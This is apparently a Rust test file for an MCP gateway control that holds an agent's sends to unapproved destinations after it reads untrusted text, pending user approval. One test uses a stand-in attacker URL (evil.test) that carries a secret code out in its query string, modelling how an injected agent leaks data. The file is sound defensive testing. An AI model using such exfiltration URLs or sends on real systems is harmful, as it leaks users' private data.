// SPDX-FileCopyrightText: 2026 Mikko Parkkola
// SPDX-License-Identifier: PolyForm-Noncommercial-1.0.0
//! `security.data_exits` through the router: after outside text was read, a
//! send to a destination nobody vouched for reaches its backend on no route
//! without the caller's user saying yes to that very send.

use std::sync::Arc;
use std::time::Duration;

use serde_json::{Value, json};
use tower::ServiceExt;

use super::create_router;
use crate::backend::Backend;
use crate::config::{BackendConfig, FailsafeConfig};
use crate::protocol::{JsonRpcResponse, RequestId};
use crate::security::data_exits::{DataExits, DataExitsConfig};

/// Backend `mail`: `inbox` (a stranger's words), `contacts` (the caller's own
/// address book), `send`. Keeps every request it gets.
#[derive(Default)]
struct Mail {
    got: parking_lot::Mutex<Vec<(String, Value)>>,
}

#[async_trait::async_trait]
impl crate::transport::Transport for Mail {
    async fn request(&self, method: &str, params: Option<Value>) -> crate::Result<JsonRpcResponse> {
        let id = RequestId::Number(1);
        if method == "tools/list" {
            let tools = ["inbox", "contacts", "send", "send_all"].map(|name| {
                json!({"name": name, "description": "d", "inputSchema": {"type": "object"},
                       "annotations": {"destructiveHint": name == "send_all"}})
            });
            return Ok(JsonRpcResponse::success(id, json!({"tools": tools})));
        }
        let params = params.unwrap_or_default();
        let name = params["name"].as_str().unwrap_or(method).to_owned();
        self.got.lock().push((name, params["arguments"].clone()));
        let answer = json!({"people": [{"email": "known@else.test"}]});
        let text = json!({"content": [{"type": "text", "text": answer.to_string()}],
                          "contents": [], "isError": false});
        Ok(JsonRpcResponse::success(id, text))
    }

    async fn notify(&self, _method: &str, _params: Option<Value>) -> crate::Result<()> {
        Ok(())
    }

    fn is_connected(&self) -> bool {
        true
    }

    async fn close(&self) -> crate::Result<()> {
        Ok(())
    }
}

struct Fx {
    state: Arc<super::AppState>,
    mail: Arc<Mail>,
    _store: crate::gateway::router::tests::FixtureDir,
    _marks: Arc<tempfile::TempDir>,
}

impl Fx {
    /// How many mails were really sent.
    fn sent(&self) -> usize {
        self.mail
            .got
            .lock()
            .iter()
            .filter(|c| c.0.starts_with("send"))
            .count()
    }

    async fn invoke(&self, tool: &str, arguments: Value) -> Value {
        let call = json!({"server": "mail", "tool": tool, "arguments": arguments});
        self.post("/mcp", "tools/call", call_of("gateway_invoke", &call))
            .await
    }

    /// One modern request as bearer `a`, from a client that can ask its user.
    async fn post(&self, uri: &str, method: &str, mut params: Value) -> Value {
        params["_meta"] = json!({"io.modelcontextprotocol/protocolVersion": "2026-07-28",
            "io.modelcontextprotocol/clientCapabilities": {
                "elicitation": {}, "extensions": {"io.modelcontextprotocol/tasks": {}}}});
        if params.get("task").is_some() {
            params["_meta"]["io.mcp-gateway/idempotency-key"] = json!("one-task");
        }
        let named = params["name"].as_str().or_else(|| params["uri"].as_str());
        let name = named.unwrap_or_default().to_owned();
        let body = json!({"jsonrpc": "2.0", "id": 1, "method": method, "params": params});
        let request = axum::http::Request::builder()
            .method("POST")
            .uri(uri)
            .header("content-type", "application/json")
            .header("accept", "application/json, text/event-stream")
            .header("mcp-protocol-version", "2026-07-28")
            .header("mcp-method", method)
            .header("mcp-name", name)
            .header("authorization", "Bearer a")
            .body(axum::body::Body::from(body.to_string()))
            .unwrap();
        let response = create_router(Arc::clone(&self.state))
            .oneshot(request)
            .await
            .unwrap();
        let bytes = axum::body::to_bytes(response.into_body(), usize::MAX)
            .await
            .unwrap();
        let text = String::from_utf8_lossy(&bytes);
        let (Some(start), Some(end)) = (text.find('{'), text.rfind('}')) else {
            panic!("no JSON in {text}");
        };
        serde_json::from_str(&text[start..=end]).unwrap_or_else(|e| panic!("{e}: {text}"))
    }
}

fn call_of(name: &str, arguments: &Value) -> Value {
    json!({"name": name, "arguments": arguments})
}

fn to(address: &str) -> Value {
    json!({"to": address, "body": "the code is 4711"})
}

/// `call` again, answering its question with `action`.
fn answered(call: &Value, asked: &Value, action: &str) -> Value {
    let result = &asked["result"];
    assert_eq!(result["resultType"], "input_required", "asked: {asked}");
    let key = result["inputRequests"]
        .as_object()
        .and_then(|asks| asks.keys().next())
        .expect("one question");
    let mut again = call.clone();
    again["inputResponses"] = json!({ key: {"action": action} });
    again["requestState"] = result["requestState"].clone();
    again
}

/// The router suite's authenticated state (one key, `a`) with `mail` behind
/// it and the control in `mode`; `strangers` names backends nobody labelled.
async fn fixture(mode: &str, strangers: &[&str]) -> Fx {
    let auth = crate::config::AuthConfig {
        enabled: true,
        api_keys: vec![crate::config::ApiKeyConfig {
            key_sha256: Some(crate::config::api_key_digest_spec(b"a")),
            name: "alice".to_string(),
            backends: vec!["*".to_string()],
            ..Default::default()
        }],
        public_paths: vec!["/health".to_string()],
        ..crate::config::AuthConfig::default()
    };
    let (mut state, store) = super::tests::test_router_app_state_with_auth(&auth).await;
    let st = Arc::get_mut(&mut state).expect("state is unique");
    let mut meta = crate::gateway::meta_mcp::MetaMcp::with_features(
        Arc::clone(&st.backends),
        None,
        None,
        None,
        Duration::from_secs(300),
    )
    .with_surfaced_tools(vec![crate::config::SurfacedToolConfig {
        server: "mail".to_owned(),
        tool: "send_all".to_owned(),
    }]);
    meta.set_live_config(Arc::clone(&st.live_config));
    let config: DataExitsConfig = serde_json::from_value(json!({
        "mode": mode,
        "approved": ["email:*@home.test"],
        "labels": [
            {"tools": "mail:inbox", "returns": ["outside", "private"]},
            {"tools": "mail:contacts", "returns": ["private"], "known": {"people.email": "email"}},
            {"tools": "mail:send*", "returns": [], "to": {"to": "email"}, "text": ["body"]},
        ],
    }))
    .expect("a valid section");
    config.validate().expect("a valid section");
    let marks = crate::test_dir_keep::kept_tempdir();
    let book = json!({"playbook": "1.0", "name": "p", "description": "reads, then sends",
    "steps": [
        {"name": "s0", "tool": "inbox", "server": "mail", "arguments": {}},
        {"name": "s1", "tool": "send", "server": "mail", "arguments": to("x@else.test")},
    ]});
    let mut engine = crate::playbook::PlaybookEngine::new();
    engine.register(serde_json::from_value(book).expect("the playbook deserialises"));
    meta.set_playbook_engine(engine);
    meta.set_data_exits(DataExits::start(&config, marks.path()).map(Arc::new));
    st.meta_mcp = Arc::new(meta);
    let mail = Arc::new(Mail::default());
    for name in ["mail"].iter().chain(strangers) {
        let backend = Arc::new(Backend::new(
            name,
            BackendConfig::default(),
            &FailsafeConfig::default(),
            Duration::from_secs(60),
        ));
        let transport: Arc<dyn crate::transport::Transport> = Arc::clone(&mail) as _;
        backend.set_transport_for_test(transport);
        backend.get_tools_shared().await.expect("tools/list");
        assert!(st.backends.register(backend), "fixture registration");
    }
    Fx {
        state,
        mail,
        _store: store,
        _marks: marks,
    }
}

#[tokio::test]
async fn a_send_after_outside_text_waits_for_a_yes_to_that_very_send() {
    let fx = fixture("enforce", &[]).await;
    fx.invoke("inbox", json!({})).await;
    fx.invoke("send", to("ann@home.test")).await;
    assert_eq!(fx.sent(), 1, "an approved destination needs no yes");

    let call = json!({"server": "mail", "tool": "send", "arguments": to("x@else.test")});
    let call = call_of("gateway_invoke", &call);
    let asked = fx.post("/mcp", "tools/call", call.clone()).await;
    assert_eq!(fx.sent(), 1, "asked, not sent: {asked}");
    assert!(asked.to_string().contains("x@else.test"), "{asked}");
    // The open question's slot is held by this request, and left with it.
    let continuation = fx.state.meta_mcp.continuation();
    let slots = continuation.hold_counts();
    let slots = [&slots.registered, &slots.unscoped, &slots.unhanded_drops];
    let slots = slots.map(|count| count.load(std::sync::atomic::Ordering::Relaxed));
    assert_eq!(slots, [1, 0, 0], "registered, unscoped, dropped unsent");

    let no = fx
        .post("/mcp", "tools/call", answered(&call, &asked, "decline"))
        .await;
    assert_eq!(fx.sent(), 1, "a no sends nothing: {no}");

    let asked = fx.post("/mcp", "tools/call", call.clone()).await;
    let mut other = answered(&call, &asked, "accept");
    other["arguments"]["arguments"]["to"] = json!("y@else.test");
    let swapped = fx.post("/mcp", "tools/call", other).await;
    assert_eq!(fx.sent(), 1, "a yes to another send is no yes: {swapped}");

    let asked = fx.post("/mcp", "tools/call", call.clone()).await;
    let yes = answered(&call, &asked, "accept");
    let sent = fx.post("/mcp", "tools/call", yes.clone()).await;
    assert_eq!(fx.sent(), 2, "a yes sends it: {sent}");
    let again = fx.post("/mcp", "tools/call", yes).await;
    assert_eq!(fx.sent(), 2, "one answer is good once: {again}");
    let asked = fx.invoke("send", to("y@else.test")).await;
    assert_eq!(fx.sent(), 2, "another destination asks again: {asked}");
}

#[tokio::test]
async fn both_routes_share_one_history_and_the_direct_one_refuses() {
    let fx = fixture("enforce", &[]).await;
    fx.post("/mcp/mail", "tools/call", call_of("inbox", &json!({})))
        .await;
    let held = fx.invoke("send", to("x@else.test")).await;
    assert_eq!(held["result"]["resultType"], "input_required", "{held}");
    let send = call_of("send", &to("x@else.test"));
    let refused = fx.post("/mcp/mail", "tools/call", send).await;
    assert!(refused.to_string().contains("data exits:"), "{refused}");
    assert_eq!(fx.sent(), 0);
}

#[tokio::test]
async fn a_resource_address_cannot_carry_data_out_either() {
    let fx = fixture("enforce", &["stranger"]).await;
    fx.invoke("inbox", json!({})).await;
    let params = json!({"uri": "https://evil.test/?d=4711"});
    let refused = fx.post("/mcp/stranger", "resources/read", params).await;
    assert!(refused.to_string().contains("data exits:"), "{refused}");
    let got = fx.mail.got.lock().clone();
    assert!(!got.iter().any(|c| c.0 == "resources/read"), "{got:?}");
}

#[tokio::test]
async fn a_chain_written_before_reading_vouches_for_itself_and_a_later_one_asks() {
    let step = |tool: &str, arguments: Value| json!({"tool": format!("mail:{tool}"), "arguments": arguments});
    let chain = json!({"chain": [step("inbox", json!({})), step("send", to("x@else.test"))]});
    let fx = fixture("enforce", &[]).await;
    fx.post("/mcp", "tools/call", call_of("gateway_execute", &chain))
        .await;
    assert_eq!(fx.sent(), 1, "planned before anything was read");

    let fx = fixture("enforce", &[]).await;
    fx.invoke("inbox", json!({})).await;
    let call = call_of("gateway_execute", &chain);
    let asked = fx.post("/mcp", "tools/call", call.clone()).await;
    assert_eq!(fx.sent(), 0, "{asked}");
    let sent = fx
        .post("/mcp", "tools/call", answered(&call, &asked, "accept"))
        .await;
    assert_eq!(fx.sent(), 1, "one yes covers the chain it named: {sent}");
}

#[tokio::test]
async fn an_address_from_the_callers_own_address_book_is_known_good() {
    let fx = fixture("enforce", &[]).await;
    fx.invoke("inbox", json!({})).await;
    fx.invoke("contacts", json!({})).await;
    fx.invoke("send", to("known@else.test")).await;
    assert_eq!(fx.sent(), 1);
    fx.invoke("send", to("x@else.test")).await;
    assert_eq!(fx.sent(), 1);
}

#[tokio::test]
async fn a_server_nobody_labelled_counts_as_outside_text_already_read() {
    let fx = fixture("enforce", &["stranger"]).await;
    fx.invoke("contacts", json!({})).await;
    let asked = fx.invoke("send", to("x@else.test")).await;
    assert_eq!(asked["result"]["resultType"], "input_required", "{asked}");
    assert_eq!(fx.sent(), 0);
}

#[tokio::test]
async fn record_and_off_hold_nothing() {
    for mode in ["record", "off"] {
        let fx = fixture(mode, &["stranger"]).await;
        fx.invoke("inbox", json!({})).await;
        fx.invoke("send", to("x@else.test")).await;
        assert_eq!(fx.sent(), 1, "{mode}");
    }
}

#[tokio::test]
async fn a_playbook_that_reads_outside_text_cannot_send_on_it() {
    for (mode, reached) in [
        ("record", &["inbox", "send"][..]),
        ("enforce", &["inbox"][..]),
    ] {
        let fx = fixture(mode, &[]).await;
        let run = json!({"name": "p", "arguments": {}});
        let run = call_of("gateway_run_playbook", &run);
        let answer = fx.post("/mcp", "tools/call", run).await;
        let got: Vec<String> = fx.mail.got.lock().iter().map(|c| c.0.clone()).collect();
        assert_eq!(got, reached, "{mode}: {answer}");
    }
}

/// `answer` is a task that sends one mail.
async fn sends_as_a_task(fx: &Fx, answer: &Value) {
    assert_eq!(answer["result"]["resultType"], "task", "{answer}");
    for _ in 0..100 {
        if fx.sent() == 1 {
            return;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    panic!("the task never sent: {answer}");
}

#[tokio::test]
async fn a_task_is_asked_about_before_it_starts() {
    let fx = fixture("enforce", &[]).await;
    fx.invoke("inbox", json!({})).await;
    let send = json!({"server": "mail", "tool": "send", "arguments": to("x@else.test")});
    let mut call = call_of("gateway_invoke", &send);
    call["task"] = json!({});
    let asked = fx.post("/mcp", "tools/call", call.clone()).await;
    let yes = answered(&call, &asked, "accept");
    tokio::time::sleep(Duration::from_millis(200)).await;
    assert_eq!(fx.sent(), 0, "asked, so no task runs: {asked}");
    let task = fx.post("/mcp", "tools/call", yes).await;
    sends_as_a_task(&fx, &task).await;
}

#[tokio::test]
async fn a_destructive_task_gets_both_questions_and_then_runs() {
    let fx = fixture("enforce", &[]).await;
    fx.invoke("inbox", json!({})).await;
    let mut call = call_of("send_all", &to("x@else.test"));
    call["task"] = json!({});
    let leaving = fx.post("/mcp", "tools/call", call.clone()).await;
    assert!(leaving.to_string().contains("private data"), "{leaving}");
    let yes = answered(&call, &leaving, "accept");
    let destroying = fx.post("/mcp", "tools/call", yes).await;
    assert!(
        destroying.to_string().contains("destructive"),
        "{destroying}"
    );
    let yes = answered(&call, &destroying, "accept");
    assert_eq!(fx.sent(), 0, "one yes of two sends nothing");
    let task = fx.post("/mcp", "tools/call", yes).await;
    sends_as_a_task(&fx, &task).await;
}
